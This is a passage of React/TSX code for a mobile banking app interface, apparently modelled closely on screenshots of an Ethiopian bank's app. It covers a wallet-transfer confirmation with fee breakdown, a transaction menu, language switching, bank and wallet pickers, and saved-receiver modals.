                        className="absolute top-4 right-5 text-gray-700 hover:text-black p-1 transition-colors cursor-pointer"
                        aria-label="Close"
                      >
                        <X className="w-6 h-6 stroke-[2]" />
                      </button>

                      {/* Title */}
                      <h3 className="text-center font-normal text-[#2b2b2b] text-[length:calc(3.2*var(--cbe-u))] pt-1">
                        Wallet Transfer
                      </h3>

                      {/* Centered Large Amount */}
                      <div className="text-center mt-1 mb-5 flex items-baseline justify-center gap-1.5">
                        <span className="text-[length:calc(5.8*var(--cbe-u))] font-bold text-black tracking-tight">
                          {walletAmount || '1'}
                        </span>
                        <span className="text-[length:calc(2.6*var(--cbe-u))] font-semibold text-black tracking-wide">
                          ETB
                        </span>
                      </div>

                      {/* Dynamic Fee Breakdown Rows */}
                      {(() => {
                        const fees = calculateTransferFees(walletAmount || '1');
                        return (
                          <div className="w-full space-y-1.5 text-[length:calc(2.85*var(--cbe-u))]">
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Service Charge</span>
                              <span className="text-[#1f2937] font-medium">{fees.serviceChargeFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Disaster Response Fund</span>
                              <span className="text-[#1f2937] font-medium">{fees.disasterFundFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Tax amount</span>
                              <span className="text-[#1f2937] font-medium">{fees.taxAmountFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Total charges</span>
                              <span className="text-[#1f2937] font-medium">{fees.totalChargesFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Total Deductions</span>
                              <span className="text-[#1f2937] font-medium">{fees.totalDeductionsFormatted}</span>
                            </div>
                          </div>
                        );
                      })()}

                      {/* Purple Confirm Button */}
                      <button
                        type="button"
                        onClick={handleConfirmWalletTransfer}
                        className="w-full mt-6 py-3.5 bg-[#8b278e] hover:bg-[#7a227d] active:scale-[0.99] text-white font-medium text-[length:calc(3.3*var(--cbe-u))] rounded-[16px] shadow-sm transition-all duration-150 cursor-pointer"
                      >
                        Confirm
                      </button>
                    </motion.div>
                  </motion.div>
                )}
              </AnimatePresence>
            </motion.div>
            );
          })()}

          {/* STEP 18: TRANSACTION DETAIL MENU SCREEN (Exact uploaded PNG: transaction__1724e170.png) */}
          {currentStep === 18 && (
            <motion.div
              key="step-18-transaction-menu"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#f1eaf2] flex flex-col overflow-hidden select-none"
            >
              <div
                className="w-full h-full overflow-y-auto overflow-x-hidden bg-[#f1eaf2]"
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
              >
                <div className="min-h-full w-full flex flex-col bg-[#f1eaf2]">
                  <PngSlice
                    src="/assets/aistudio/transaction__1724e170.png"
                    alt="Transaction Detail"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={0}
                    sliceHeight={430}
                  >
                    {/* Hotspot: Top-Left Back Button -> Back to Home */}
                    <button
                      type="button"
                      onClick={() => setCurrentStep(4)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.0, 1527, 0, 430),
                        left: '2.5%',
                        width: '18.0%',
                        height: sliceHeightPct(5.4, 1527, 430),
                      }}
                      aria-label="Back to Home"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                    />

                    {/* Hotspot: Top-Right Search Icon */}
                    <button
                      type="button"
                      onClick={() => {}}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.4, 1527, 0, 430),
                        left: '82.0%',
                        width: '8.5%',
                        height: sliceHeightPct(4.6, 1527, 430),
                      }}
                      aria-label="Search"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full"
                    />

                    {/* Hotspot: Top-Right Language Switcher (EN / አማ -> Opens Change Language Screen) */}
                    <button
                      type="button"
                      onClick={openChangeLanguageScreen}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.4, 1527, 0, 430),
                        left: '90.8%',
                        width: '8.5%',
                        height: sliceHeightPct(4.6, 1527, 430),
                      }}
                      aria-label="Change Language"
                      title="Change Language / ቋንቋ ይምረጡ"
                      className={`cursor-pointer border-0 outline-none active:opacity-50 transition-opacity z-30 rounded-lg flex items-center justify-center ${
                        appLang === 'am' ? 'bg-[#8d288e]' : 'bg-transparent'
                      }`}
                    >
                      {appLang === 'am' && (
                        <span
                          style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                          className="text-white leading-none font-sans"
                        >
                          {CBE_UI_TEXT.langBadge[appLang]}
                        </span>
                      )}
                    </button>

                    {/* Hotspot: Card 1 - Recent Transactions -> Navigates to Step 11 (Recent Transactions List) */}
                    <button
                      type="button"
                      onClick={() => setCurrentStep(11)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(8.38, 1527, 0, 430),
                        left: '4.5%',
                        width: '91.0%',
                        height: sliceHeightPct(8.51, 1527, 430),
                      }}
                      aria-label="Recent Transactions"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 active:scale-[0.99] transition-all z-20 rounded-2xl"
                    />

                    {/* Hotspot: Card 2 - Mini Statement */}
                    <button
                      type="button"
                      onClick={() => {
                        setReceiptToast(
                          appLang === 'am'
                            ? 'ሚኒ ስቴትመንት: በቅርብ ቀን'
                            : 'Mini Statement: Provide transactions by date'
                        );
                        setTimeout(() => setReceiptToast(''), 2200);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(18.79, 1527, 0, 430),
                        left: '4.5%',
                        width: '91.0%',
                        height: sliceHeightPct(8.64, 1527, 430),
                      }}
                      aria-label="Mini Statement"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 active:scale-[0.99] transition-all z-20 rounded-2xl"
                    />
                  </PngSlice>

                  <div className="flex-1 min-h-0 w-full bg-[#f1eaf2]" />
                </div>
              </div>

              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-black/85 py-2 px-3 rounded-full shadow-xl backdrop-blur-xs"
                >
                  {receiptToast}
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 19: CHANGE LANGUAGE SCREEN */}
          {currentStep === 19 && (
            <motion.div
              key="step-19-change-language"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full flex flex-col overflow-hidden select-none z-20"
            >
              <ChangeLanguageScreen
                currentLang={appLang}
                onSelectLang={(lang) => {
                  setAppLang(lang);
                  setCurrentStep(langReturnStep || 4);
                }}
                onBack={() => setCurrentStep(langReturnStep || 4)}
              />
            </motion.div>
          )}
        </AnimatePresence>

        {/* SELECT BANKS BOTTOM SHEET (Fixed sheet_header.png + real-time search + smoothly scrollable bank cards) */}
        <AnimatePresence>
          {isSelectBankSheetOpen && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-50 bg-black/55 backdrop-blur-[1px] flex flex-col justify-end select-none"
              onClick={() => setIsSelectBankSheetOpen(false)}
            >
              <motion.div
                initial={{ y: '100%' }}
                animate={{ y: 0 }}
                exit={{ y: '100%' }}
                transition={{ type: 'spring', damping: 28, stiffness: 280 }}
                onClick={(e) => e.stopPropagation()}
                className="w-full h-[74%] bg-[#f2f2f2] rounded-t-[28px] overflow-hidden flex flex-col shadow-2xl relative"
              >
                {/* 1. FIXED HEADER: sheet_header.png (Handle, Select Banks title & Search Bar) */}
                <div
                  className="relative shrink-0 w-full select-none"
                  style={{ aspectRatio: '720 / 198' }}
                >
                  {/* eslint-disable-next-line @next/next/no-img-element */}
                  <img
                    src="/assets/banks/sheet_header.png"
                    alt="Select Banks Header"
                    className="w-full h-full object-fill pointer-events-none select-none block"
                    draggable={false}
                  />

                  {/* Top drag handle / close area */}
                  <button
                    type="button"
                    onClick={() => setIsSelectBankSheetOpen(false)}
                    className="absolute top-0 left-0 right-0 h-[38%] bg-transparent cursor-pointer border-0 outline-none"
                    aria-label="Close"
                  />

                  {/* Interactive Search Input mapped directly over the 'Search Banks' input box */}
                  <div
                    style={{
                      position: 'absolute',
                      top: '43.0%',
                      left: '23.5%',
                      width: '67.0%',
                      height: '49.0%',
                    }}
                    className="flex items-center"
                  >
                    {bankSearchTerm && (
                      <div className="absolute inset-0 bg-white rounded-r-full -z-10" />
                    )}
                    <input
                      type="text"
                      value={bankSearchTerm}
                      onChange={(e) => setBankSearchTerm(e.target.value)}
                      placeholder=""
                      className="w-full h-full bg-transparent border-none outline-none text-[#1a1a1a] text-[length:calc(2.7*var(--cbe-u))] font-normal px-1"
                    />
                    {bankSearchTerm && (
                      <button
                        type="button"
                        onClick={() => setBankSearchTerm('')}
                        className="text-gray-400 hover:text-gray-700 text-sm font-bold pr-2.5 cursor-pointer"
                        aria-label="Clear Search"
                      >
                        ×
                      </button>
                    )}
                  </div>
                </div>

                {/* 2. SCROLLABLE BANKS LIST: Smoothly scrolls underneath the fixed header as specified in user instructions */}
                <div className="flex-1 w-full overflow-y-auto overflow-x-hidden px-3.5 pt-2 pb-8 space-y-2.5 scroll-smooth">
                  {filteredBanks.map((bank) => (
                    <div
                      key={bank.id}
                      onClick={() => {
                        const prevBankId = selectedBank?.id;
                        setSelectedBank(bank);
                        setIsSelectBankSheetOpen(false);
                        setBankSearchTerm('');
                        setBankTransferError('');
                        if (prevBankId !== bank.id) {
                          const cleanAcc = bankAccountNumber.trim();
                          const matched = cleanAcc.length >= 5
                            ? savedBankReceivers.find((r) => r.accountNumber === cleanAcc && r.bankId === bank.id)
                            : undefined;
                          if (matched) {
                            setBankReceiverName(matched.accountName);
                            hasTriggeredUssdForBankRef.current = true;
                            hasResolvedBankUssdNameRef.current = true;
                          } else {
                            setBankReceiverName('');
                            hasTriggeredUssdForBankRef.current = false;
                            hasResolvedBankUssdNameRef.current = false;
                          }
                        }
                      }}
                      className="w-full cursor-pointer active:scale-[0.985] transition-transform select-none rounded-[16px] overflow-hidden shadow-xs hover:shadow-md"
                    >
                      {bank.image ? (
                        <>
                          {/* eslint-disable-next-line @next/next/no-img-element */}
                          <img
                            src={bank.image}
                            alt={bank.name}
                            className="w-full h-auto block select-none pointer-events-none"
                            draggable={false}
                          />
                        </>
                      ) : (
                        <div className="w-full h-[calc(11.8*var(--cbe-u))] bg-white border border-slate-100 rounded-[16px] px-[calc(3.2*var(--cbe-u))] flex items-center gap-[calc(3*var(--cbe-u))] select-none pointer-events-none">
                          <div className="w-[calc(7.6*var(--cbe-u))] h-[calc(7.6*var(--cbe-u))] rounded-full bg-purple-50 border border-purple-200 flex items-center justify-center text-[#7a1c7d] shrink-0">
                            <Landmark className="w-[calc(4*var(--cbe-u))] h-[calc(4*var(--cbe-u))]" />
                          </div>
                          <div className="min-w-0 flex-1">
                            <div className="text-[length:calc(3.0*var(--cbe-u))] font-semibold text-[#1c1b1f] truncate">
                              {bank.name}
                            </div>
                            <div className="text-[length:calc(2.1*var(--cbe-u))] text-gray-500">
                              Click to select the bank
                            </div>
                          </div>
                        </div>
                      )}
                    </div>
                  ))}

                  {filteredBanks.length === 0 && (
                    <div className="w-full py-12 text-center text-gray-500 text-[length:calc(2.8*var(--cbe-u))] font-medium">
                      No banks found matching &quot;{bankSearchTerm}&quot;
                    </div>
                  )}
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* SAVED BANK RECEIVERS MODAL (Accessible via contact icon on Bank Account input) */}
        <AnimatePresence>
          {isSavedBankModalOpen && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-3 sm:p-4 select-none"
            >
              <motion.div
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col max-h-[88%]"
              >
                {/* Modal Header */}
                <div className="bg-[#7a1c7d] px-4 py-3 text-white flex items-center justify-between shrink-0">
                  <div className="flex items-center space-x-2">
                    <User className="w-4 h-4 text-[#f2bf9d]" />
                    <h3 className="font-bold text-sm tracking-wide">
                      የተቀመጡ የባንክ ተቀባዮች (Saved Bank Accounts)
                    </h3>
                  </div>
                  <button
                    type="button"
                    onClick={() => {
                      setIsSavedBankModalOpen(false);
                      setIsAddSavedBankModalOpen(false);
                      setNewBankReceiverAcc('');
                      setNewBankReceiverName('');
                    }}
                    className="text-white/80 hover:text-white text-lg font-bold p-1 cursor-pointer"
                  >
                    ×
                  </button>
                </div>

                {/* Content */}
                <div className="p-3.5 overflow-y-auto flex-1 space-y-3">
                  {isAddSavedBankModalOpen ? (
                    /* Add Bank Receiver Form */
                    <div className="space-y-3">
                      <div className="text-xs font-bold text-[#7a1c7d] border-b pb-1">
                        አዲስ የባንክ ሂሳብ መዝግብ (Add Bank Account)
                      </div>

                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          ባንክ ይምረጡ (Select Bank)
                        </label>
                        <select
                          value={newBankReceiverBankId}
                          onChange={(e) => setNewBankReceiverBankId(e.target.value)}
                          className="w-full px-2.5 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800 bg-white"
                        >
                          {ALL_BANKS.map((b) => (
                            <option key={b.id} value={b.id}>
                              {b.name}
                            </option>
                          ))}
                        </select>
                      </div>

                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          የሂሳብ ቁጥር (Bank Account Number)
                        </label>
                        <input
                          type="text"
                          value={newBankReceiverAcc}
                          onChange={(e) => setNewBankReceiverAcc(e.target.value.replace(/[^0-9a-zA-Z]/g, ''))}
                          placeholder="e.g. 01320847291000"
                          className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                        />
                      </div>

                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          የተቀባይ ስም (Receiver Name)
                        </label>
                        <input
                          type="text"
                          value={newBankReceiverName}
                          onChange={(e) => setNewBankReceiverName(e.target.value)}
                          placeholder="e.g. ABEBE BIKILA"
                          className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                        />
                      </div>

                      <div className="flex items-center space-x-2 pt-1">
                        <button
                          type="button"
                          onClick={() => {
                            if (!newBankReceiverAcc.trim() || !newBankReceiverName.trim()) return;
                            const targetBank = ALL_BANKS.find((b) => b.id === newBankReceiverBankId) || ALL_BANKS[0];
                            const item: SavedBankReceiver = {
                              id: `bank-rec-${Date.now()}`,
                              bankId: targetBank.id,
                              bankName: targetBank.name,
                              accountNumber: newBankReceiverAcc.trim(),
                              accountName: newBankReceiverName.trim(),
                            };
                            setSavedBankReceivers((prev) => [item, ...prev]);
                            setIsAddSavedBankModalOpen(false);
                            setNewBankReceiverAcc('');
                            setNewBankReceiverName('');
                          }}
                          className="flex-1 bg-[#7a1c7d] hover:bg-[#68176b] text-white py-2 rounded-xl text-xs font-bold transition-colors cursor-pointer shadow-sm"
                        >
                          አስቀምጥ (Save)
                        </button>
                        <button
                          type="button"
                          onClick={() => {
                            setIsAddSavedBankModalOpen(false);
                            setNewBankReceiverAcc('');
                            setNewBankReceiverName('');
                          }}
                          className="px-3 py-2 border border-slate-300 text-slate-700 hover:bg-slate-100 rounded-xl text-xs font-bold transition-colors cursor-pointer"
                        >
                          ተመለስ (Cancel)
                        </button>
                      </div>
                    </div>
                  ) : (
                    /* List of Saved Bank Accounts */
                    <div className="space-y-2.5">
                      <div className="flex items-center justify-between pb-1 border-b border-slate-100">
                        <span className="text-[11px] font-bold text-slate-600">
                          የተቀመጡ አካውንቶች ({savedBankReceivers.length})
                        </span>
                        <button
                          type="button"
                          onClick={() => setIsAddSavedBankModalOpen(true)}
                          className="inline-flex items-center space-x-1 text-[11px] font-bold text-[#7a1c7d] hover:underline cursor-pointer bg-purple-50 hover:bg-purple-100 px-2.5 py-1 rounded-lg transition-colors"
                        >
                          <Plus className="w-3.5 h-3.5" />
                          <span>አዲስ መዝግብ</span>
                        </button>
                      </div>

                      <div className="space-y-2 max-h-64 overflow-y-auto pr-0.5">
                        {savedBankReceivers.length === 0 ? (
                          <div className="text-center py-6 text-xs text-slate-400">
                            ምንም የተቀመጠ የባንክ ሂሳብ የለም (No saved bank accounts)
                          </div>
                        ) : (
                          savedBankReceivers.map((r) => {
                            const bObj = ALL_BANKS.find((b) => b.id === r.bankId);
                            return (
                              <div
                                key={r.id}
                                className="group flex items-center justify-between p-2.5 rounded-xl border border-slate-200 bg-slate-50/70 hover:bg-purple-50/40 hover:border-purple-300 transition-all cursor-pointer"
                                onClick={() => {
                                  if (bObj) setSelectedBank(bObj);
                                  setBankAccountNumber(r.accountNumber);
                                  setBankReceiverName(r.accountName);
                                  hasTriggeredUssdForBankRef.current = true;
                                  hasResolvedBankUssdNameRef.current = true;
                                  setIsSavedBankModalOpen(false);
                                }}
                              >
                                <div className="flex items-center space-x-2.5 min-w-0 flex-1 pr-2">
                                  <div className="w-8 h-8 rounded-full bg-[#7a1c7d]/10 text-[#7a1c7d] flex items-center justify-center font-bold text-xs shrink-0">
                                    {r.accountName.charAt(0).toUpperCase()}
                                  </div>
                                  <div className="min-w-0 flex-1">
                                    <div className="text-xs font-bold text-slate-800 truncate">
                                      {r.accountName}
                                    </div>
                                    <div className="text-[11px] font-medium text-[#7a1c7d] truncate">
                                      {r.bankName}
                                    </div>
                                    <div className="text-[10px] text-slate-500 truncate font-mono">
                                      {r.accountNumber}
                                    </div>
                                  </div>
                                </div>
                                <button
                                  type="button"
                                  onClick={(e) => {
                                    e.stopPropagation();
                                    setSavedBankReceivers((prev) => prev.filter((item) => item.id !== r.id));
                                  }}
                                  className="text-slate-400 hover:text-red-600 p-1 rounded-lg transition-colors cursor-pointer"
                                  aria-label="Delete saved account"
                                >
                                  <Trash2 className="w-3.5 h-3.5" />
                                </button>
                              </div>
                            );
                          })
                        )}
                      </div>
                    </div>
                  )}
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* SELECT WALLETS BOTTOM SHEET (Fixed sheet_header.png + real-time search + smoothly scrollable wallet cards) */}
        <AnimatePresence>
          {isSelectWalletSheetOpen && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-50 bg-black/55 backdrop-blur-[1px] flex flex-col justify-end select-none"
              onClick={() => setIsSelectWalletSheetOpen(false)}
            >
              <motion.div
                initial={{ y: '100%' }}
                animate={{ y: 0 }}
                exit={{ y: '100%' }}
                transition={{ type: 'spring', damping: 28, stiffness: 280 }}
                onClick={(e) => e.stopPropagation()}
                className="w-full h-[74%] bg-[#f2f2f2] rounded-t-[28px] overflow-hidden flex flex-col shadow-2xl relative"
              >
                {/* 1. FIXED HEADER: sheet_header.png (Handle, Select Banks title & Search Bar) */}
                <div
                  className="relative shrink-0 w-full select-none"
                  style={{ aspectRatio: '604 / 142' }}
                >
                  {/* eslint-disable-next-line @next/next/no-img-element */}
                  <img
                    src="/assets/wallets/sheet_header.png"
                    alt="Select Banks Header"
                    className="w-full h-full object-fill pointer-events-none select-none block"
                    draggable={false}
                  />

                  {/* Top drag handle / close area */}
                  <button
                    type="button"
                    onClick={() => setIsSelectWalletSheetOpen(false)}
                    className="absolute top-0 left-0 right-0 h-[38%] bg-transparent cursor-pointer border-0 outline-none"
                    aria-label="Close"
                  />

                  {/* Interactive Search Input mapped directly over the 'Search Banks' input box */}
                  <div
                    style={{
                      position: 'absolute',
                      top: '39.0%',
                      left: '23.5%',
                      width: '67.0%',
                      height: '48.0%',
                    }}
                    className="flex items-center"
                  >
                    {walletSearchTerm && (
                      <div className="absolute inset-0 bg-white rounded-r-full -z-10" />
                    )}
                    <input
                      type="text"
                      value={walletSearchTerm}
                      onChange={(e) => setWalletSearchTerm(e.target.value)}
                      placeholder=""
                      className="w-full h-full bg-transparent border-none outline-none text-[#1a1a1a] text-[length:calc(2.7*var(--cbe-u))] font-normal px-1"
                    />
                    {walletSearchTerm && (
                      <button
                        type="button"
                        onClick={() => setWalletSearchTerm('')}
                        className="text-gray-400 hover:text-gray-700 text-sm font-bold pr-2.5 cursor-pointer"
                        aria-label="Clear Search"
                      >
                        ×
                      </button>
                    )}
                  </div>
                </div>

                {/* 2. SCROLLABLE WALLETS LIST: Smoothly scrolls underneath the fixed header starting right where the cards begin */}
                <div className="flex-1 w-full overflow-y-auto overflow-x-hidden px-3.5 pt-2 pb-8 space-y-2.5 scroll-smooth">
                  {filteredWallets.map((wallet) => (
                    <div
                      key={wallet.id}
                      onClick={() => {
                        setSelectedWallet(wallet);
                        setIsSelectWalletSheetOpen(false);
                        setWalletSearchTerm('');
                        setWalletTransferError('');
                        hasTriggeredUssdForWalletRef.current = false;
                        hasResolvedWalletUssdNameRef.current = false;
                        const cleanAcc = walletAccountNumber.trim();
                        if (cleanAcc.length >= 5) {
                          const matched = savedWalletReceivers.find(
                            (r) => r.accountNumber === cleanAcc && r.walletId === wallet.id
                          );
                          if (matched) {
                            setWalletReceiverName(matched.accountName);
                            hasTriggeredUssdForWalletRef.current = true;
                            hasResolvedWalletUssdNameRef.current = true;
                          } else {
                            setWalletReceiverName('');
                          }
                        } else {
                          setWalletReceiverName('');
                        }
                      }}
                      className="w-full cursor-pointer active:scale-[0.985] transition-transform select-none rounded-[16px] overflow-hidden shadow-xs hover:shadow-md"
                    >
                      {/* eslint-disable-next-line @next/next/no-img-element */}
                      <img
                        src={wallet.image}
                        alt={wallet.name}
                        className="w-full h-auto block select-none pointer-events-none"
                        draggable={false}
                      />
                    </div>
                  ))}

                  {filteredWallets.length === 0 && (
                    <div className="w-full py-12 text-center text-gray-500 text-[length:calc(2.8*var(--cbe-u))] font-medium">
                      No wallet or micro finance found matching &quot;{walletSearchTerm}&quot;
                    </div>
                  )}
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* SAVED WALLET RECEIVERS MODAL */}
        <AnimatePresence>
          {isSavedWalletModalOpen && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-3 sm:p-4 select-none"
            >
              <motion.div
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col max-h-[88%]"
              >
                {/* Modal Header */}
                <div className="bg-[#7a1c7d] px-4 py-3 text-white flex items-center justify-between shrink-0">
                  <div className="flex items-center space-x-2">
                    <User className="w-4 h-4 text-[#f2bf9d]" />
                    <h3 className="font-bold text-sm tracking-wide">
                      የተቀመጡ ዋሌት ተቀባዮች (Saved Wallet Accounts)
                    </h3>
                  </div>
                  <button
                    type="button"
                    onClick={() => {
                      setIsSavedWalletModalOpen(false);
                      setIsAddSavedWalletModalOpen(false);
                      setNewWalletReceiverAcc('');
                      setNewWalletReceiverName('');
                    }}
                    className="text-white/80 hover:text-white text-lg font-bold p-1 cursor-pointer"
                  >
                    ×
                  </button>
                </div>

                {/* Content */}
                <div className="p-3.5 overflow-y-auto flex-1 space-y-3">
                  {isAddSavedWalletModalOpen ? (
                    /* Add Wallet Receiver Form */
                    <div className="space-y-3">
                      <div className="text-xs font-bold text-[#7a1c7d] border-b pb-1">
                        አዲስ የዋሌት ሂሳብ መዝግብ (Add Wallet Account)
                      </div>

                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          ዋሌት ይምረጡ (Select Wallet / Microfinance)
                        </label>
                        <select
                          value={newWalletReceiverWalletId}
                          onChange={(e) => setNewWalletReceiverWalletId(e.target.value)}
                          className="w-full px-2.5 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800 bg-white"
                        >
                          {ALL_WALLETS.map((w) => (
                            <option key={w.id} value={w.id}>
                              {w.name}
                            </option>
                          ))}
                        </select>
                      </div>

                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          የሂሳብ ቁጥር (Wallet Account Number)
                        </label>
                        <input
                          type="text"
                          value={newWalletReceiverAcc}
                          onChange={(e) => setNewWalletReceiverAcc(e.target.value.replace(/[^0-9a-zA-Z]/g, ''))}
                          placeholder="e.g. 0911223344"
                          className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                        />
                      </div>

                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          የተቀባይ ስም (Receiver Name)
                        </label>
                        <input
                          type="text"
                          value={newWalletReceiverName}
                          onChange={(e) => setNewWalletReceiverName(e.target.value)}
                          placeholder="e.g. ABEBE BIKILA"
                          className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                        />
                      </div>

                      <div className="flex items-center space-x-2 pt-1">
                        <button
                          type="button"
                          onClick={() => {
                            if (!newWalletReceiverAcc.trim() || !newWalletReceiverName.trim()) return;
                            const targetWallet = ALL_WALLETS.find((w) => w.id === newWalletReceiverWalletId) || ALL_WALLETS[0];
                            const item: SavedWalletReceiver = {
                              id: `wallet-rec-${Date.now()}`,
                              walletId: targetWallet.id,
                              walletName: targetWallet.name,
                              accountNumber: newWalletReceiverAcc.trim(),
                              accountName: newWalletReceiverName.trim(),
                            };
                            setSavedWalletReceivers((prev) => [item, ...prev]);
                            setIsAddSavedWalletModalOpen(false);
                            setNewWalletReceiverAcc('');
                            setNewWalletReceiverName('');
                          }}
                          className="flex-1 bg-[#7a1c7d] hover:bg-[#68176b] text-white py-2 rounded-xl text-xs font-bold transition-colors cursor-pointer shadow-sm"
                        >
                          አስቀምጥ (Save)
                        </button>
                        <button
                          type="button"
                          onClick={() => {
                            setIsAddSavedWalletModalOpen(false);
                            setNewWalletReceiverAcc('');
                            setNewWalletReceiverName('');
                          }}
                          className="px-3 py-2 border border-slate-300 text-slate-700 hover:bg-slate-100 rounded-xl text-xs font-bold transition-colors cursor-pointer"
                        >
                          ተመለስ (Cancel)
                        </button>
                      </div>
                    </div>
                  ) : (
                    /* List of Saved Wallet Accounts */
                    <div className="space-y-2.5">
                      <div className="flex items-center justify-between pb-1 border-b border-slate-100">
                        <span className="text-[11px] font-bold text-slate-600">
                          የተቀመጡ ዋሌቶች ({savedWalletReceivers.length})
                        </span>
                        <button
                          type="button"
                          onClick={() => setIsAddSavedWalletModalOpen(true)}
                          className="inline-flex items-center space-x-1 text-[11px] font-bold text-[#7a1c7d] hover:underline cursor-pointer bg-purple-50 hover:bg-purple-100 px-2.5 py-1 rounded-lg transition-colors"
                        >
                          <Plus className="w-3.5 h-3.5" />
                          <span>አዲስ መዝግብ</span>
                        </button>
                      </div>

                      <div className="space-y-2 max-h-64 overflow-y-auto pr-0.5">
                        {savedWalletReceivers.length === 0 ? (
                          <div className="text-center py-6 text-xs text-slate-400">
                            ምንም የተቀመጠ የዋሌት ሂሳብ የለም (No saved wallet accounts)
                          </div>
                        ) : (
                          savedWalletReceivers.map((r) => {
                            const wObj = ALL_WALLETS.find((w) => w.id === r.walletId);
                            return (
                              <div
                                key={r.id}
                                className="group flex items-center justify-between p-2.5 rounded-xl border border-slate-200 bg-slate-50/70 hover:bg-purple-50/40 hover:border-purple-300 transition-all cursor-pointer"
                                onClick={() => {
                                  if (wObj) setSelectedWallet(wObj);
                                  setWalletAccountNumber(r.accountNumber);
                                  setWalletReceiverName(r.accountName);
                                  hasTriggeredUssdForWalletRef.current = true;
                                  hasResolvedWalletUssdNameRef.current = true;
                                  setIsSavedWalletModalOpen(false);
                                }}
                              >
                                <div className="flex items-center space-x-2.5 min-w-0 flex-1 pr-2">
                                  <div className="w-8 h-8 rounded-full bg-[#7a1c7d]/10 text-[#7a1c7d] flex items-center justify-center font-bold text-xs shrink-0">
                                    {r.accountName.charAt(0).toUpperCase()}
                                  </div>
                                  <div className="min-w-0 flex-1">
                                    <div className="text-xs font-bold text-slate-800 truncate">
                                      {r.accountName}
                                    </div>
                                    <div className="text-[11px] font-medium text-[#7a1c7d] truncate">
                                      {r.walletName}
                                    </div>
                                    <div className="text-[10px] text-slate-500 truncate font-mono">
                                      {r.accountNumber}
                                    </div>
                                  </div>
                                </div>
                                <button
                                  type="button"
                                  onClick={(e) => {
                                    e.stopPropagation();
                                    setSavedWalletReceivers((prev) => prev.filter((item) => item.id !== r.id));
                                  }}
                                  className="text-slate-400 hover:text-red-600 p-1 rounded-lg transition-colors cursor-pointer"
                                  aria-label="Delete saved account"
                                >
                                  <Trash2 className="w-3.5 h-3.5" />
                                </button>
                              </div>
                            );
                          })
                        )}
                      </div>
                    </div>
                  )}
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* SAVED RECEIVERS MANAGEMENT MODAL (Accessible on Step 6 CBE Account and Step 15 Phone Number via long-press on Search icon or Contact picker) */}
